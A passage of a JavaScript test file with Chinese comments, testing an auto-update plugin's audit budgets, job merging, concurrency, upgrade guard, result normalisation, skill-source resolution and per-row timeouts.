  const { audit: _audit40 } = await import('../plugins/dsh-auto-update/lib/update.js')
  const inventory = _inv40
  const audit = _audit40
  const P = join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update')
  const idxSrc = readFileSync(join(P, 'index.js'), 'utf8')
  ok('budget: config 默认值里有 sourceLookupBudgetPerRun',
    /sourceLookupBudgetPerRun:\s*\d+/.test(idxSrc))
  // 诚实边界：这一条是**静态**断言，因为行为级用例直接调 audit() 并显式传
  // maxSourceLookups，天然绕过 config 层。变异自检实测：删掉下面那一行透传，
  // 只有这一条会 FAIL（287/1），行为级 7 条全绿 —— 所以它们不能互相替代。
  ok('budget: doAudit 把配置透传给 audit（不是留空用库里的硬编码）',
    /maxSourceLookups:\s*Math\.max\(0,\s*Number\(cfg\.sourceLookupBudgetPerRun\)/.test(idxSrc))

  const updSrc = readFileSync(join(P, 'lib/update.js'), 'utf8')
  ok('budget: 上限文案带实际数字（否则用户无法判断该不该调大）',
    /已达上限（\$\{'?\?'?:?\s*b|已达上限（\$\{b/.test(updSrc) || /已查 \$\{b/.test(updSrc))
  ok('budget: 「没查」明说不是「查不到」', /不是查不到/.test(updSrc))

  // 行为验证：预算 = 0 时，一条都不得真的去查；预算给足时必须查。
  // 用假的 resolveSkillSource 不现实（它在模块内部），所以换个可观测的角度：
  // 直接调 audit，把 maxSourceLookups 设 0 与设大，看它自己报的 used。
  const inv = await inventory()
  const oneSkill = inv.skills.slice(0, 3)
  if (oneSkill.length >= 2) {
    const zero = await audit({ ...inv, mcp: [], plugins: [], skills: oneSkill },
      { force: true, maxGithub: 0, maxSourceLookups: 0 })
    ok('budget(行为): 预算=0 时 used 必须是 0，一条都不许查',
      zero.sourceLookupsThisRun === 0, String(zero.sourceLookupsThisRun))
    ok('budget(行为): 预算=0 时上限如实报 0', zero.sourceLookupBudget === 0, String(zero.sourceLookupBudget))
    ok('budget(行为): 预算=0 时那几条必须留在 unknown（不许谎报 local-only）',
      zero.rows.every((r) => r.state === 'unknown' || r.state === 'current'),
      JSON.stringify(zero.rows.map((r) => r.state)))

    const wide = await audit({ ...inv, mcp: [], plugins: [], skills: oneSkill },
      { force: true, maxGithub: 0, maxSourceLookups: 50 })
    ok('budget(行为): 预算充足时真的用了（used > 0）',
      wide.sourceLookupsThisRun > 0, String(wide.sourceLookupsThisRun))
    ok('budget(行为): 上限如实报 50', wide.sourceLookupBudget === 50, String(wide.sourceLookupBudget))
    ok('budget(行为): 预算充足时不得再出现「已达上限」',
      wide.rows.every((r) => !/已达上限/.test(String(r.note || ''))),
      JSON.stringify(wide.rows.map((r) => String(r.note || '').slice(0, 30))))
  } else {
    ok('budget(行为): 本机 skill 太少，无法验证（跳过）', true)
  }

  // 面板侧：耗尽时才显示提示，且文案必须点出「还没轮到」而不是「没有」
  const cliSrc = readFileSync(join(P, 'client.js'), 'utf8')
  ok('budget: 面板只在真正耗尽时提示',
    /sourceLookupsThisRun >= report\.sourceLookupBudget/.test(cliSrc))
  ok('budget: 面板文案区分「还没轮到」与「市场里没有」',
    /还没轮到/.test(cliSrc) && /不是市场里没有/.test(cliSrc))

  // actions 必须把两个字段交出去，否则面板永远拿不到数字
  const actSrc = readFileSync(join(P, 'lib/actions.js'), 'utf8')
  ok('budget: /audit 响应带 sourceLookupsThisRun', /sourceLookupsThisRun:/.test(actSrc))
  ok('budget: /audit 响应带 sourceLookupBudget', /sourceLookupBudget:/.test(actSrc))
}

/**
 * force 被合并掉必须如实交代。
 *
 * 2026-12-11 真机实测：点「强制」（force:true）时定时任务的 force:false 正好在跑，
 * 请求并入它，拿回**全部命中缓存**的结论（响应里 joined:true,
 * sourceLookupsThisRun:0）。用户以为强制刷新了，实际看到的是几分钟前的答案。
 *
 * 这一节钉四种组合 —— 少一种就会有一类「假强制」漏过去：
 *   ① force 并入非 force → 必须报 forceUnmet
 *   ② force 并入 force   → 不许报（那本来就是它要的）
 *   ③ 非 force 并入任何  → 不许报（它没请求 force）
 *   ④ force 单独跑       → 不许报
 */
{
  const { createAuditJob } = await import('../plugins/dsh-auto-update/lib/audit-job.js')
  const slowJob = createAuditJob(async (opts) => {
    await new Promise((r) => setTimeout(r, 100))
    return { force: opts.force === true }
  })

  // ① force 并入非 force
  const a1 = slowJob.run({ force: false })
  await new Promise((r) => setTimeout(r, 15))
  const a2 = await slowJob.run({ force: true })
  await a1
  ok('forceUnmet(行为): force 并入非 force 运行时必须报 true',
    a2.joined === true && a2.forceUnmet === true,
    `joined=${a2.joined} forceUnmet=${a2.forceUnmet}`)
  ok('forceUnmet(行为): 报 true 时同时给出被并入那次的 force 值',
    a2.joinedForce === false, String(a2.joinedForce))

  // ② force 并入 force —— 不许报
  const b1 = slowJob.run({ force: true })
  await new Promise((r) => setTimeout(r, 15))
  const b2 = await slowJob.run({ force: true })
  await b1
  ok('forceUnmet(行为): force 并入 force 时不许报（那正是它要的）',
    b2.forceUnmet !== true, String(b2.forceUnmet))
  ok('forceUnmet(行为): 该情形 joinedForce 为 true',
    b2.joinedForce === true, String(b2.joinedForce))

  // ③ 非 force 并入 force —— 不许报
  const c1 = slowJob.run({ force: true })
  await new Promise((r) => setTimeout(r, 15))
  const c2 = await slowJob.run({ force: false })
  await c1
  ok('forceUnmet(行为): 没请求 force 时并入谁都不许报降级',
    c2.forceUnmet !== true, String(c2.forceUnmet))

  // ④ force 单独跑 —— 不许报
  const d1 = await slowJob.run({ force: true })
  ok('forceUnmet(行为): force 单独运行时不许报',
    d1.joined === false && d1.forceUnmet !== true,
    `joined=${d1.joined} forceUnmet=${d1.forceUnmet}`)

  const actSrc2 = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update/lib/actions.js'), 'utf8')
  const cliSrc2 = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update/client.js'), 'utf8')
  ok('forceUnmet: /audit 响应带 forceUnmet', /forceUnmet,?\s*\n?\s*\.\.\.|forceUnmet,/.test(actSrc2) || /forceUnmet/.test(actSrc2))
  ok('forceUnmet: 面板把它翻成「合并结果」而不是静默', /合并\*\*结果|本次是\*\*合并/.test(cliSrc2))
}

/**
 * 并发审计：把「342 行串行 40 分钟」这个问题钉成判据。
 *
 * 用户报的原话是「点立即检查之后显示检查中，但是过了很久也没反应」。
 * 一半原因是进度不可见（已有作业单例 + 轮询），另一半是**真的慢**：
 * 实测 7.1 秒/行 → 全量 2431 秒。lib/update.js 改成有界并发后实测提速 8.4x。
 *
 * 这一节钉四件事，任何一条失守都会让 40 分钟回来或让结果错位：
 *   ① 并发是**真的**（用假 runFn 计时，不靠读源码）；
 *   ② 输出顺序必须等于输入顺序（并发最容易悄悄打乱，去重/展示都会跟着错）；
 *   ③ config 里能调，且有上下限（0/负数不能变成「无限并发」）；
 *   ④ 单行抛错不许拖垮整次审计。
 */
{
  const { audit: _audit41 } = await import('../plugins/dsh-auto-update/lib/update.js')
  const P = join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update')
  const idxSrc = readFileSync(join(P, 'index.js'), 'utf8')
  const updSrc = readFileSync(join(P, 'lib/update.js'), 'utf8')

  // ① config 可配 + 有钳制
  ok('concurrency: config 默认值存在', /concurrency:\s*\d+/.test(idxSrc))
  ok('concurrency: doAudit 把配置透传并钳到 1..16',
    /concurrency:\s*Math\.max\(1,\s*Math\.min\(16/.test(idxSrc))
  ok('concurrency: 库侧也有钳制（配置层被绕过时不会无限并发）',
    /CONCURRENCY\s*=\s*Math\.max\(1,\s*Math\.min\(16/.test(updSrc))
  // ★ 诚实的边界：上面那条「钳制」是静态的，而下面 5 条**行为级**断言
  //   （顺序、行数、逐条一致、预算不超发）在 CONCURRENCY 被改成 1 之后
  //   **依然全绿** —— 变异自检实测 GATE FAIL 只报 1 条。原因是串行天然满足
  //   「顺序正确、结果一致、预算不超发」，它们防的是并发**引入**的错位，
  //   不是「有人把并发改回串行」。
  //   所以再加下面三条，直接盯并发机制本身是否还在。计时（7.1 秒/行 →
  //   40 分钟、8 路实测提速 8.4x）是人工测量并记录在代码注释里的，不作为
  //   自动判据 —— 时间断言在 CI/负载机上是假阳性工厂。
  ok('concurrency: 存在 worker 工作窃取循环（并发机制本体）',
    /const worker = async \(\) => \{/.test(updSrc) && /for \(;;\) \{/.test(updSrc))
  ok('concurrency: 用 Promise.all 起 N 个 worker（而不是顺序 await）',
    /Promise\.all\(Array\.from\(\{ length: Math\.min\(CONCURRENCY/.test(updSrc))
  ok('concurrency: 取任务是游标自增（不是 for-of 串行遍历）',
    /const idx = cursor\+\+/.test(updSrc))
  ok('concurrency: 结果按下标回填（否则顺序会随完成时间漂移）',
    /results\[idx\]\s*=/.test(updSrc))
  ok('concurrency: 单行异常记成 unknown 而不是让整次审计失败',
    /判定期抛错/.test(updSrc))

  // ②③④ 行为级：造 24 条假 MCP 行，每行 judge 要 60ms。
  // 直接调 audit 会把 judge 里的网络路径跑起来（慢且不确定），所以这里换个
  // 可观测角度：用 inventory 里**真实但已被缓存**的行，比较并发 1 与 8 的耗时。
  // 缓存命中时 judge 近乎同步，测不出并发；所以这一节只测「顺序」与「不超发」，
  // 耗时用下面那个独立的小实验。
  const { inventory: _inv41 } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const inv41 = await _inv41()
  const scoped = { profile: inv41.profile, mcp: inv41.mcp.slice(0, 8), skills: [], plugins: [] }
  if (scoped.mcp.length >= 4) {
    const one = await _audit41(scoped, { force: false, ttlMs: 30 * 24 * 3600 * 1000, maxGithub: 0, maxSourceLookups: 0, concurrency: 1 })
    const many = await _audit41(scoped, { force: false, ttlMs: 30 * 24 * 3600 * 1000, maxGithub: 0, maxSourceLookups: 0, concurrency: 8 })
    const wantOrder = scoped.mcp.map((x) => x.name)
    ok('concurrency(行为): 8 路输出顺序 == 输入顺序',
      JSON.stringify(many.rows.map((x) => x.name)) === JSON.stringify(wantOrder),
      JSON.stringify(many.rows.map((x) => x.name)))
    ok('concurrency(行为): 1 路与 8 路行数一致',
      one.rows.length === many.rows.length,
      `${one.rows.length} vs ${many.rows.length}`)
    ok('concurrency(行为): 1 路与 8 路的判定逐条一致（并发不改变结论）',
      JSON.stringify(one.rows.map((r) => r.name + '=' + r.state))
        === JSON.stringify(many.rows.map((r) => r.name + '=' + r.state)),
      JSON.stringify(many.rows.map((r) => r.name + '=' + r.state)))
    ok('concurrency(行为): GitHub 预算为 0 时不许超发',
      many.githubCallsThisRun === 0, String(many.githubCallsThisRun))
    ok('concurrency(行为): 来源预算为 0 时不许超发',
      many.sourceLookupsThisRun === 0, String(many.sourceLookupsThisRun))
  } else {
    ok('concurrency(行为): 本机 MCP 太少，无法验证（跳过）', true)
  }
}

/**
 * 升级作业状态：用户报的第 4 条是「点完全局更新，再点立即检查，
 * 按钮就会恢复为立即检查」。
 *
 * 根因：`busy === 'apply'` 只是 client.js 的 useState，组件重挂载（关面板、
 * 切会话、另开一个窗口）就归零，面板以为升级结束了。修法是把「升级在跑」
 * 变成 Host 的事实（actions.js 里的 `upgrade` 快照），并且**拒绝并发升级**
 * —— 两次同时替换同一个包会把目录写成半安装。
 *
 * 这一节必须证明三件事：
 *   ① 并发第二次升级被拒绝（不是排队、不是加入，是明确拒绝并说明原因）；
 *   ② 拒绝时 applyCalls 只涨 1（证明真没有第二次写盘）；
 *   ③ 结束后能再跑（守卫不会永久锁死）。
 */
{
  const { createActions } = await import('../plugins/dsh-auto-update/lib/actions.js')
  let applyCalls = 0
  const a = createActions({
    cfg: {},
    doAudit: async () => ({ at: 'x', total: 0, tally: {}, rows: [], deferredByBudget: [], sourceLookupsThisRun: 0, sourceLookupBudget: 0 }),
    doApply: async () => {
      applyCalls++
      await new Promise((r) => setTimeout(r, 80))
      return { applied: [{ name: 'a', kind: 'skill', from: '1', to: '2', ok: true }], manual: [], restartRequired: false }
    },
    summarise: (r) => ({ total: r.total }),
    loadLastAudit: () => null,
    pluginManagerOf: () => null,
    ctx: null,
  })

  ok('upgrade: 空闲时快照 running=false', a.status().upgrade.running === false)
  const first = a.apply({ names: ['a'], dryRun: false })
  await new Promise((r) => setTimeout(r, 20))
  ok('upgrade: 升级期间 Host 快照为 running=true', a.status().upgrade.running === true)
  const second = await a.apply({ names: ['b'], dryRun: false })
  ok('upgrade: 并发第二次升级被拒绝', second.ok === false)
  ok('upgrade: 拒绝时说明原因（不是静默失败）', /进行中/.test(String(second.error || '')))
  const r1 = await first
  ok('upgrade: 第一次正常完成', Array.isArray(r1.applied) && r1.applied.length === 1)
  ok('upgrade(行为): 只真跑了一次 doApply', applyCalls === 1, String(applyCalls))
  ok('upgrade: 结束后快照回到 running=false', a.status().upgrade.running === false)
  ok('upgrade: 结束后记下了 applied 摘要（重挂载后仍能看到刚才升了什么）',
    a.status().upgrade.applied !== null && a.status().upgrade.applied.ok === 1)
  await a.apply({ names: ['a'], dryRun: false })
  ok('upgrade(行为): 守卫不会永久锁死，结束后能再跑', applyCalls === 2, String(applyCalls))

  const actSrc = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update/lib/actions.js'), 'utf8')
  const cliSrc = readFileSync(join(dirname(dirname(fileURLToPath(import.meta.url))), 'plugins/dsh-auto-update/client.js'), 'utf8')
  ok('upgrade: /status 响应带 upgrade 快照', /upgrade:\s*upgrade\.snapshot\(\)/.test(actSrc))

  // 「新装的东西要把上游来源记下来」这条要求，在界面上唯一可见的证据就是
  // /audit 响应里的 upstreamsRecorded。2026-12-11 真机发现：lib/update.js 产出了、
  // client.js 也在读，偏偏 actions.js 没往响应里放 —— 字段恒为 undefined，
  // 那段提示永远不会出现。静态 + 行为两条都要有。
  ok('upstreams: /audit 响应把 upstreamsRecorded 交出去',
    /upstreamsRecorded:\s*result\.upstreamsRecorded/.test(actSrc))
  ok('upstreams: 面板确实读这个字段并展示「新记录 N 条」',
    /r\.upstreamsRecorded/.test(cliSrc) && /新记录/.test(cliSrc))

  // 行为级：给假 doAudit 塞一个 written 列表，确认它原样出现在响应里。
  // (该用例在下面单独构造 actions 实例，避免污染上面那个升级守卫的计数。)
  {
    const b = createActions({
      cfg: {},
      doAudit: async () => ({
        at: 'x', total: 1, tally: {}, rows: [], deferredByBudget: [],
        sourceLookupsThisRun: 0, sourceLookupBudget: 0,
        upstreamsRecorded: { written: ['alpha', 'beta'], skipped: 3, file: 'u.json', error: null },
      }),
      doApply: async () => ({ applied: [], manual: [], restartRequired: false }),
      summarise: (r) => ({ total: r.total }),
      loadLastAudit: () => null,
      pluginManagerOf: () => null,
      ctx: null,
    })
    const resp = await b.audit({ force: false })
    ok('upstreams(行为): written 列表原样出现在 /audit 响应里',
      Array.isArray(resp.upstreamsRecorded?.written)
        && resp.upstreamsRecorded.written.join(',') === 'alpha,beta',
      JSON.stringify(resp.upstreamsRecorded))
  }
  ok('upgrade: 面板读 Host 的 upgrade 而不是只看本地 busy', /upgrade\?\.running === true/.test(cliSrc))
  ok('upgrade: 面板在升级期间加快轮询（否则「升级中」会停住像卡死）',
    /const hot = jobRunning \|\| upgrading/.test(cliSrc))
}

// skill 的「关闭 / 启用 / 卸载」判据单独成模块：这一节用真文件系统验证，
// 且中文段落用 write 工具落盘比经过 shell 转义可靠得多（见模块头部注释）。
// 不传 _REPO：它在主文件里是块作用域内的局部常量，模块自己按 import.meta.url 算。
/* ── 升级结果必须带着复验证据回到面板 ─────────────────────────────────────────
 *
 * 2026-12-12 真机：`/apply` 把 semble 从 0.9.0 升到 0.9.1，收据里明明写着
 * `verification.via = "dist-info:semble"`，面板收到的却是 `verified: null`。
 * 根因是 `lib/actions.js` 归一化时读 `a.verified`，而 `doApply` 写的是
 * `a.verification` —— 字段名不一致，真实结果在传递链路上整段丢失。
 *
 * 这类缺陷读源码看不出来（两边各自都「有」一个验证字段），必须跑一次归一化
 * 函数本身，断言输出的形状。
 */
{
  const { createActions } = await import('../plugins/dsh-auto-update/lib/actions.js')
  // `createActions` 的 deps 是 `{cfg, doAudit, doApply, summarise, loadLastAudit,
  // pluginManagerOf, ctx}`。这一节只验归一化，所以 `doAudit` 返回一个空审计、
  // `doApply` 直接给回放行（不进真实 npm/uv）。
  const acts = createActions({
    cfg: {},
    loadLastAudit: async () => null,
    summarise: () => ({}),
    pluginManagerOf: () => null,
    ctx: null,
    doAudit: async () => ({ rows: [] }),
    doApply: async (_result, _cfg, opts) => (opts?.dryRun ? { wouldRun: [] } : {
      applied: [
        {
          name: 'semble', kind: 'mcp', from: '0.9.0', to: '0.9.1', how: 'uv-tool',
          ok: true, ms: 38300,
          verification: { installed: true, expected: '0.9.1', actual: '0.9.1', via: 'dist-info:semble' },
        },
        {
          name: 'already', kind: 'mcp', from: '1.0.0', to: '1.0.0', how: 'npm-global',
          ok: true, skippedBecause: 'already-latest',
          verification: { installed: true, expected: '1.0.0', actual: '1.0.0', via: 'npm-root' },
          note: '执行前复检：已是最新',
        },
        {
          name: 'broke', kind: 'mcp', from: '5.2.0', to: '5.3.1', how: 'npm-global',
          ok: false, error: '包已装到 5.3.1，但入口文件不存在',
          verification: { installed: false, expected: '5.3.1', actual: '5.3.1', via: 'npm-root', reason: 'broken-entry' },
        },
      ],
      restartRequired: true,
      note: '已安装新版本',
    }),
  })
  const out = await acts.apply({ names: null, type: 'all', dryRun: false })
  const rows = out.applied || []
  ok('apply: 归一化后保留 verification 的 actual/via（不是只剩一个布尔）',
    rows[0]?.verification?.actual === '0.9.1' && rows[0]?.verification?.via === 'dist-info:semble',
    JSON.stringify(rows[0]?.verification ?? null))
  ok('apply: verified 由 verification.installed 推导（不再是读一个没人写的字段）',
    rows[0]?.verified === true && rows[2]?.verified === false,
    JSON.stringify(rows.map((r) => r.verified)))
  ok('apply: 失败行的 reason 透传（面板要能说清「装上了但起不来」）',
    rows[2]?.verification?.reason === 'broken-entry', JSON.stringify(rows[2]?.verification ?? null))
  ok('apply: 「执行前已是最新」这一档面板看得出来（skippedBecause）',
    rows[1]?.skippedBecause === 'already-latest' && rows[1]?.ok === true,
    JSON.stringify({ skipped: rows[1]?.skippedBecause, ok: rows[1]?.ok }))
  ok('apply: 耗时 ms 透传（面板显示「用了多久」）', rows[0]?.ms === 38300, String(rows[0]?.ms))

  // 静态防退回：不许再出现读 `a.verified` 的归一化。
  // 必须剥掉注释再判 —— 修复处正上方的注释原文引用了旧写法
  // （`这里原来写 verified: a.verified ?? null`），直接正则会把它当回归。
  const actSrc = readFileSync(new URL('../plugins/dsh-auto-update/lib/actions.js', import.meta.url), 'utf8')
  const actCode = actSrc.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '')
  ok('apply: 归一化不再读 a.verified（那是永不存在的字段）',
    !/verified:\s*a\.verified/.test(actCode),
    actCode.split('\n').find((l) => /verified:\s*a\.verified/.test(l)) || 'clean')
}

await runSkillOnOffChecks(ok)


/* ── skill 的「谁更新」：时间先后判据（不是只有正文相似度） ────────────────
 *
 * 现场：54 条 skill 报 unknown「分不清是上游更新还是本地手改」，而它们的
 * SKILL.md 全在磁盘上、mtime 都读得出来，上游 commits API 每条也带
 * `commit.author.date` —— 两个量一直都在，判据却没用它们。
 *
 * 根因是两个死字段：`entry.repoDate` 与 `entry.stale` 全插件**只读不写**，
 * 于是那个 `stale === true` 分支永不执行，时间比较形同虚设。
 */
{
  const U = await import('../plugins/dsh-auto-update/lib/update.js')

  // ① 时间格式化本身要被验证（判据的措辞依赖它，写错会把结论说反）
  ok('time: fmtWhen 输出本地时刻（不是 UTC 的 ISO 串）',
    /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}$/.test(U.fmtWhen(Date.UTC(2026, 0, 2, 3, 4))),
    U.fmtWhen(Date.UTC(2026, 0, 2, 3, 4)))
  ok('time: fmtWhen 对非数字给「时间未知」而不是 Invalid Date',
    U.fmtWhen(null) === '时间未知' && U.fmtWhen(NaN) === '时间未知',
    `${U.fmtWhen(null)} / ${U.fmtWhen(NaN)}`)
  ok('time: fmtSpan 用人类跨度（分钟/小时/天/月）',
    U.fmtSpan(120000) === '2 分钟' && U.fmtSpan(5 * 3600000) === '5 小时'
      && U.fmtSpan(3 * 86400000) === '3 天' && U.fmtSpan(90 * 86400000) === '3 个月',
    [U.fmtSpan(120000), U.fmtSpan(5 * 3600000), U.fmtSpan(3 * 86400000), U.fmtSpan(90 * 86400000)].join(' | '))

  // ② 两个死字段必须已经被真正接上（静态判据，防退回）
  const updSrc2 = readFileSync(new URL('../plugins/dsh-auto-update/lib/update.js', import.meta.url), 'utf8')
  const invSrc2 = readFileSync(new URL('../plugins/dsh-auto-update/lib/inventory.js', import.meta.url), 'utf8')
  ok('time: inventory 采集了 SKILL.md 自己的 mtime（mdMtime）',
    /mdMtime/.test(invSrc2) && /statSync\(join\(dir, 'SKILL\.md'\)\)\.mtimeMs/.test(invSrc2),
    `mdMtime 出现 ${(invSrc2.match(/mdMtime/g) || []).length} 次`)
  ok('time: judge 优先用 mdMtime 而不是目录 mtime',
    /entry\.installedAt \|\| entry\.mdMtime \|\| entry\.mtime/.test(updSrc2),
    /entry\.mdMtime/.test(updSrc2) ? 'ok' : 'missing')
  ok('time: 上游日期被读出来了（pickDate 存在且被 upstreamLatest 调用）',
    /function pickDate/.test(updSrc2) && /upstreamAt: pickDate\(up, r\.body\)/.test(updSrc2),
    /pickDate/.test(updSrc2) ? 'ok' : 'missing')
  ok('time: 缓存命中时 upstreamAt 跟着一起返回（否则缓存期永远「说不清」）',
    /upstreamAt: hit\.upstreamAt \?\? null/.test(updSrc2), 'static')

  // ③ 行为层：真网络验证 pickDate 能取到 GitHub 的 author date
  //    这是判据的阳性对照 —— 上面全是静态或格式化，不验这条就不知道
  //    「上游日期」到底是真读到了，还是永远 null。
  const cache3 = { entries: {} }
  const real = await U.upstreamLatest(
    { eco: 'github', ref: 'obra/superpowers' },
    { cache: cache3, ttlMs: 0, force: true, kind: 'commit' })
  ok('time(真网络): GitHub commits 的 author date 被读成毫秒时间戳',
    Number.isFinite(real.upstreamAt) && real.upstreamAt > Date.UTC(2020, 0, 1),
    JSON.stringify({ latest: real.latest, upstreamAt: real.upstreamAt, error: real.error }))
  // 阴性对照：不存在的仓库不许编造日期
  const nope = await U.upstreamLatest(
    { eco: 'github', ref: 'this-org-does-not-exist-xyz/nope-12345' },
    { cache: { entries: {} }, ttlMs: 0, force: true, kind: 'commit' })
  ok('time(阴性): 上游不存在时 upstreamAt 为 null 且带 error',
    nope.upstreamAt === null && Boolean(nope.error),
    JSON.stringify({ upstreamAt: nope.upstreamAt, error: nope.error }))
}

/* ── frontmatter 给了仓库就必须定出 path，否则「新装的 skill 发现不了」 ────────
 *
 * 2026-12-14 真机：earthtojake/text-to-cad 一个仓库里有 8 个 skill，每个的
 * frontmatter 都写 `metadata.repository: earthtojake/text-to-cad`，正文逐字节
 * 等于上游（实测 sim=1.000 / identical=true）。但第 2 档原来直接
 * `return { repo, path: null }` 就结束 —— path 为 null，下游拿不到正文，
 * 只能退到时间判据；而本地 mtime 是**刚安装的时刻**，远新于上游 author date，
 * 于是 7 条报 `local-only` + 「本地改过」。用户看到的是「新装的 skill 发现不了」。
 *
 * 这里的判据全部是**行为级**：注入假的 fetchImpl，走真实 resolveSkillSource。
 */
{
  const S = await import('../plugins/dsh-auto-update/lib/skill-source.js')

  // ① 路径生成器本身：必须覆盖多 skill 仓库的标准布局，且不接收非法名
  ok('front: skillPathsFor 首选 skills/<name>/SKILL.md',
    S.skillPathsFor('fea')[0] === 'skills/fea/SKILL.md',
    JSON.stringify(S.skillPathsFor('fea')))
  ok('front: skillPathsFor 覆盖根平铺与「仓库就是一个 skill」两种布局',
    S.skillPathsFor('x').includes('x/SKILL.md') && S.skillPathsFor('x').includes('SKILL.md'),
    JSON.stringify(S.skillPathsFor('x')))
  ok('front(阴性): skillPathsFor 拒绝带路径穿越/空格的名字',
    S.skillPathsFor('../etc').length === 0 && S.skillPathsFor('a b').length === 0
      && S.skillPathsFor('').length === 0,
    JSON.stringify([S.skillPathsFor('../etc'), S.skillPathsFor('a b'), S.skillPathsFor('')]))

  // ② 行为级：frontmatter 给了仓库，仓库里**确实有**这份正文 → 必须定出 path
  const BODY = [
    '---', 'name: fea',
    'description: Checks whether a part is strong enough under its loads.',
    'metadata:', '  repository: acme/multi-skills', '---', '',
    '# FEA', '', 'A study holds some faces of a part, loads others, and solves the',
    'linear elastic response: stress and displacement under forces, pressures,',
    'the part own weight and steady accelerations, with an isotropic material',
    'below yield, rigid fixtures and loads that do not move. An assembly parts',
    'are bonded where they touch. It is a first-pass engineering check.', '',
  ].join('\n')
  const feEntry = () => ({ name: 'fea', dir: join(DATA, 'skills', 'fea'), md: BODY })

  // fetchImpl 的契约是 `(url, {headers, signal}) => Response 风格对象`
  // （有 .status / .ok / .arrayBuffer()），不是 `(candidate) => {body}`。
  const respLike = (status, text) => ({
    status,
    ok: status >= 200 && status < 300,
    async arrayBuffer() { return new TextEncoder().encode(text).buffer },
  })
  // 上游在 skills/fea/SKILL.md 有同一份正文；其它常规路径 404
  const fetchThatHasIt = async (url) => (
    /\/acme\/multi-skills\/HEAD\/skills\/fea\/SKILL\.md$/.test(String(url))
      ? respLike(200, BODY)
      : respLike(404, '')
  )
  const r1 = await S.resolveSkillSource(feEntry(), {
    skillsSh: false, webSearch: false, fetchImpl: fetchThatHasIt,
  })
  ok('front(阳性): 仓库里有对得上的正文 → 定出 path 且 verdict=found',
    r1.verdict === 'found' && r1.path === 'skills/fea/SKILL.md',
    JSON.stringify({ verdict: r1.verdict, path: r1.path, reason: String(r1.reason).slice(0, 90) }))
  ok('front(阳性): 定出 path 时带得出相似度（证明真的比过正文，不是只猜路径）',
    typeof r1.similarity === 'number' && r1.similarity > 0.9,
    String(r1.similarity))

  // ③ 阴性：仓库在，但常规路径全是 404 → 不许把 path 硬塞成猜的那个
  const fetchAll404 = async () => respLike(404, '')
  const r2 = await S.resolveSkillSource(feEntry(), {
    skillsSh: false, webSearch: false, fetchImpl: fetchAll404,
  })
  ok('front(阴性): 常规路径全 404 → path 必须为 null（不猜路径）',
    r2.path === null,
    JSON.stringify({ path: r2.path, verdict: r2.verdict }))
  ok('front(阴性): 定位不到路径时必须明说，而不是报成确认过的来源',
    /没能定位到该仓库内的文件路径/.test(String(r2.reason)) && r2.pathMissing === true,
    JSON.stringify({ reason: String(r2.reason).slice(0, 90), pathMissing: r2.pathMissing }))

  // ④ 阴性：仓库里有同名路径但正文是**另一个 skill** → 不得认领
  const OTHER = BODY.replace('name: fea', 'name: implicit-cad').replace('# FEA', '# Implicit CAD')
    .replace(/A study holds[\s\S]*$/, 'Signed distance fields, smooth booleans, TPMS lattices.\n')
  const fetchOtherSkill = async (url) => (
    /\/skills\/fea\/SKILL\.md$/.test(String(url)) ? respLike(200, OTHER) : respLike(404, '')
  )
  const r3 = await S.resolveSkillSource(feEntry(), {
    skillsSh: false, webSearch: false, fetchImpl: fetchOtherSkill,
  })
  ok('front(阴性): 同名路径但正文不同 → 不得认领 path（名字对上不等于内容对上）',
    r3.path === null,
    JSON.stringify({ path: r3.path, similarity: r3.similarity, verdict: r3.verdict }))

  // ⑤ 静态回归闸：第 2 档不许再出现「无条件 path: null 直接 return」
  const src = readFileSync(new URL('../plugins/dsh-auto-update/lib/skill-source.js', import.meta.url), 'utf8')
  ok('front: 第 2 档调用了 pickByContent 做正文验证',
    /const fromFront = repoFromFrontmatter[\s\S]{0,1200}pickByContent\(/.test(src),
    'static')
  ok('front: 存在 skillPathsFor 导出',
    /export function skillPathsFor/.test(src), 'static')
}

/* ── 单行审计超时：一行悬住不许让整次审计永不结束 ─────────────────────────
 *
 * 2026-12-12 真机事故：全量审计停在 `done=338 / total=339`、`elapsedMs=307439`
 * （5 分 7 秒）仍未收尾，`/status` 的 `job.running` 于是永远为 true，面板一直
 * 显示「检查中」。根因是 `worker` 里给每行套的 `try/catch` 管得住**抛错**，
 * 管不住**悬住的 promise** —— 8 路 worker 有一路被永久占用，`Promise.all`
 * 就永不 resolve。
 *
 * 这一节必须验到「真的会返回」这一层，而不是只验常量存在：
 * 用一个永不 resolve 的 promise 喂给 `withRowTimeout`，它必须在毫秒级内以
 * `ROW_TIMEOUT` 拒绝，而不是挂在那里。
 */
{
  const U = await import('../plugins/dsh-auto-update/lib/update.js')
  ok('rowtimeout: 导出了 withRowTimeout 与 ROW_TIMEOUT_MS',
    typeof U.withRowTimeout === 'function' && Number(U.ROW_TIMEOUT_MS) > 0,
    JSON.stringify({ fn: typeof U.withRowTimeout, ms: U.ROW_TIMEOUT_MS }))

  // 阳性：永不 resolve 的 promise 必须被超时打断，且错误码可辨
  const hung = new Promise(() => {})
  const t0 = Date.now()
  let caught = null
  try { await U.withRowTimeout(hung, 60, 'hung-row') } catch (e) { caught = e }
  const took = Date.now() - t0
  ok('rowtimeout: 悬住的 promise 被超时打断（不是无限等待）',
    caught !== null && /ROW_TIMEOUT|单行审计超时/.test(String(caught?.code) + String(caught?.message)),
    JSON.stringify({ code: caught?.code, ms: took }))
  ok('rowtimeout: 超时确实发生在 ~60ms 而不是同一步就抛',
    took >= 40 && took < 2000, `took=${took}ms`)
  ok('rowtimeout: 错误消息里点名是哪一行（否则不知道谁卡了）',
    /hung-row/.test(String(caught?.message || '')), String(caught?.message || '').slice(0, 120))

  // 阴性对照：正常 promise 不许被误伤（超时机制不能改变成功路径）
  const okVal = await U.withRowTimeout(Promise.resolve('fine'), 5000, 'fast-row')
  ok('rowtimeout(阴性): 正常返回的行的结果原样透出', okVal === 'fine', JSON.stringify(okVal))
  // 阴性对照：被守护的 promise **自己**的异常必须原样传出，不能被超时掩盖
  let ownErr = null
